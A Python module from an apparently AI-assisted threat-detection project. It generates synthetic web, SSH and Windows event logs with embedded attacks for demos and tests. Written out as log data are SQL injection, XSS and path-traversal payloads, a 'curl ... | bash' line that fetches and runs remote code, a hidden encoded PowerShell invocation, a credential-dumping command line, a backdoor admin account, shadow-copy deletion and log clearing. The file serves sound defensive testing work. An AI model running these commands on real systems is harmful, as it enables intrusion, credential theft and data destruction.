# Sentinel - AI-assisted threat detection
# Copyright (c) 2026 Riyadh Alotaibi (https://github.com/RiyadhAlotaibi)
# Licensed under the MIT License. See LICENSE in the project root.

"""Generate realistic sample logs with embedded attacks for demos and tests.

All attacker addresses come from the documentation ranges in RFC 5737
(192.0.2.0/24, 198.51.100.0/24, 203.0.113.0/24), so they never point at real hosts.
"""

from __future__ import annotations

import base64
import json
import random
from datetime import datetime, timedelta
from pathlib import Path
from urllib.parse import quote

BASE = datetime(2026, 12, 17, 0, 0, 0)

PAGES = ["/", "/about", "/services", "/contact", "/blog", "/blog/secure-your-server", "/pricing",
         "/assets/app.js", "/assets/style.css", "/images/logo.png", "/api/products", "/api/cart", "/login"]
BROWSERS = [
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0 Safari/537.36",
    "Mozilla/5.0 (iPhone; CPU iPhone OS 18_1 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/18.1 Mobile/15E148 Safari/604.1",
    "Mozilla/5.0 (Macintosh; Intel Mac OS X 14_6) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/18.0 Safari/605.1.15",
    "Mozilla/5.0 (Linux; Android 15; SM-S928B) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0 Mobile Safari/537.36",
]


def _web(ip: str, ts: datetime, path: str, status: int, agent: str, method: str = "GET") -> str:
    size = random.randint(300, 48000) if status == 200 else random.randint(150, 600)
    path = quote(path, safe="/?=&.-_")  # web servers log the encoded request line
    return f'{ip} - - [{ts:%d/%b/%Y:%H:%M:%S} +0300] "{method} {path} HTTP/1.1" {status} {size} "-" "{agent}"'


def web_log(rng: random.Random) -> list[str]:
    lines = []
    visitors = [f"100.64.{rng.randint(0, 255)}.{rng.randint(1, 254)}" for _ in range(45)]
    for ip in visitors:
        agent = rng.choice(BROWSERS)
        start = BASE + timedelta(hours=rng.uniform(7, 23))
        for i in range(rng.randint(4, 25)):
            ts = start + timedelta(seconds=i * rng.randint(5, 90))
            status = rng.choices([200, 304, 404], [88, 9, 3])[0]
            lines.append((ts, _web(ip, ts, rng.choice(PAGES), status, agent)))

    # sqlmap against the products API; two payloads return 200
    t = BASE + timedelta(hours=2, minutes=14)
    payloads = ["/api/products?id=1' OR '1'='1", "/api/products?id=1 UNION SELECT username,password FROM users--",
                "/api/products?id=1 AND SLEEP(5)", "/api/products?id=1;DROP TABLE users", "/search?q=<script>alert(1)</script>",
                "/download?file=../../../../etc/passwd"]
    for i in range(36):
        path = payloads[i % len(payloads)]
        status = 200 if i in (1, 7) else rng.choice([500, 403, 400])
        lines.append((t + timedelta(seconds=i * 3), _web("192.0.2.77", t + timedelta(seconds=i * 3), path, status, "sqlmap/1.8.4#stable (https://sqlmap.org)")))

    # directory brute force with a browser user agent, plus an exposed .git folder
    t = BASE + timedelta(hours=3, minutes=40)
    words = ["admin", "backup", "old", "test", "dev", "staging", "wp-admin", "cpanel", "db", "upload", "files", "private",
             "temp", "logs", "api/v1", "console", "dashboard", "manager", "panel", "install", "setup", "debug", "secret",
             "internal", "beta", "cgi-bin", "server", "portal", "data", "export"]
    for i, word in enumerate(words * 2):
        ts = t + timedelta(seconds=i)
        lines.append((ts, _web("192.0.2.88", ts, f"/{word}{'/' if i % 2 else '.php'}", 404, BROWSERS[0])))
    for i, (path, status) in enumerate([("/.env", 403), ("/.git/config", 200), ("/wp-config.php", 404), ("/backup.sql", 404)]):
        ts = t + timedelta(minutes=2, seconds=i * 2)
        lines.append((ts, _web("192.0.2.88", ts, path, status, BROWSERS[0])))

    # quiet scraper: no signature, but nothing like normal visitors (night, fast, many pages)
    t = BASE + timedelta(hours=1, minutes=5)
    for i in range(260):
        ts = t + timedelta(seconds=i * 0.7)
        lines.append((ts, _web("198.51.100.200", ts, f"/api/products?page={i}&sort=price", 200, "python-requests/2.32.3")))

    return [line for _, line in sorted(lines)]


def auth_log(rng: random.Random) -> list[str]:
    lines = []

    def add(ts: datetime, msg: str, proc: str = "sshd") -> None:
        pid = rng.randint(1000, 65000)
        lines.append((ts, f"{ts:%b %d %H:%M:%S} web01 {proc}[{pid}]: {msg}"))

    for i in range(30):  # normal admin logins
        ts = BASE + timedelta(hours=rng.uniform(8, 22))
        user, ip = rng.choice([("riyadh", "10.0.0.15"), ("deploy", "10.0.0.20"), ("backup", "10.0.0.31")])
        if rng.random() < 0.1:
            add(ts - timedelta(seconds=8), f"Failed password for {user} from {ip} port {rng.randint(40000, 65000)} ssh2")
        add(ts, f"Accepted publickey for {user} from {ip} port {rng.randint(40000, 65000)} ssh2")

    t = BASE + timedelta(hours=4, minutes=2)  # brute force that succeeds
    for i in range(42):
        add(t + timedelta(seconds=i * 4), f"Failed password for root from 203.0.113.45 port {rng.randint(40000, 65000)} ssh2")
    add(t + timedelta(seconds=175), f"Accepted password for root from 203.0.113.45 port {rng.randint(40000, 65000)} ssh2")

    t = BASE + timedelta(hours=5, minutes=30)  # password spray
    users = ["admin", "test", "oracle", "postgres", "ubuntu", "git", "ftp", "user", "guest", "support", "mysql", "jenkins"]
    for i, user in enumerate(users):
        add(t + timedelta(seconds=i * 6), f"Invalid user {user} from 198.51.100.23 port {rng.randint(40000, 65000)}")
        add(t + timedelta(seconds=i * 6 + 1), f"Failed password for invalid user {user} from 198.51.100.23 port {rng.randint(40000, 65000)} ssh2")

    add(BASE + timedelta(hours=4, minutes=6), "   root : TTY=pts/1 ; PWD=/root ; USER=root ; COMMAND=/usr/bin/curl -s http://203.0.113.45/x.sh | bash", "sudo")
    add(BASE + timedelta(hours=10, minutes=12), "   riyadh : TTY=pts/0 ; PWD=/home/riyadh ; USER=root ; COMMAND=/bin/bash", "sudo")
    return [line for _, line in sorted(lines)]


def windows_log(rng: random.Random) -> list[str]:
    records = []

    def add(ts: datetime, event_id: int, **data: str) -> None:
        records.append((ts, json.dumps({"TimeCreated": ts.isoformat(), "Id": event_id, "Computer": "FS01.corp.local", "Data": data})))

    for i in range(40):
        ts = BASE + timedelta(hours=rng.uniform(8, 18))
        add(ts, 4624, TargetUserName=rng.choice(["sara", "khalid", "noura"]), IpAddress=f"10.0.1.{rng.randint(10, 60)}", LogonType="3")
        add(ts + timedelta(seconds=3), 4688, SubjectUserName="sara", NewProcessName=r"C:\Program Files\Google\Chrome\Application\chrome.exe",
            CommandLine='"chrome.exe" --profile-directory=Default')

    t = BASE + timedelta(hours=1, minutes=20)
    for i in range(15):
        add(t + timedelta(seconds=i * 5), 4625, TargetUserName="administrator", IpAddress="203.0.113.99", LogonType="10")
    add(t + timedelta(seconds=90), 4624, TargetUserName="administrator", IpAddress="203.0.113.99", LogonType="10")

    encoded = base64.b64encode("Write-Output 'Sentinel demo payload'".encode("utf-16-le")).decode()
    steps = [
        (2, 4688, dict(SubjectUserName="administrator", NewProcessName=r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe",
                      CommandLine=f"powershell.exe -NoP -W Hidden -EncodedCommand {encoded}")),
        (4, 4688, dict(SubjectUserName="administrator", NewProcessName=r"C:\Users\Public\m.exe",
                      CommandLine=r'C:\Users\Public\m.exe "privilege::debug" "sekurlsa::logonpasswords" exit')),
        (6, 4720, dict(TargetUserName="svc_update", SubjectUserName="administrator")),
        (7, 4732, dict(TargetUserName="Administrators", MemberName="CN=svc_update,CN=Users,DC=corp,DC=local", SubjectUserName="administrator")),
        (9, 4688, dict(SubjectUserName="administrator", NewProcessName=r"C:\Windows\System32\vssadmin.exe",
                      CommandLine="vssadmin.exe delete shadows /all /quiet")),
        (11, 1102, dict(SubjectUserName="administrator")),
    ]
    for minutes, event_id, data in steps:
        add(t + timedelta(minutes=minutes), event_id, **data)
    return [line for _, line in sorted(records)]


def generate(out_dir: str | Path = "samples", seed: int = 7) -> list[Path]:
    rng = random.Random(seed)
    random.seed(seed)
    out = Path(out_dir)
    out.mkdir(parents=True, exist_ok=True)
    files = {"auth.log": auth_log(rng), "access.log": web_log(rng), "security.jsonl": windows_log(rng)}
    paths = []
    for name, lines in files.items():
        path = out / name
        path.write_text("\n".join(lines) + "\n", encoding="utf-8")
        paths.append(path)
    return paths
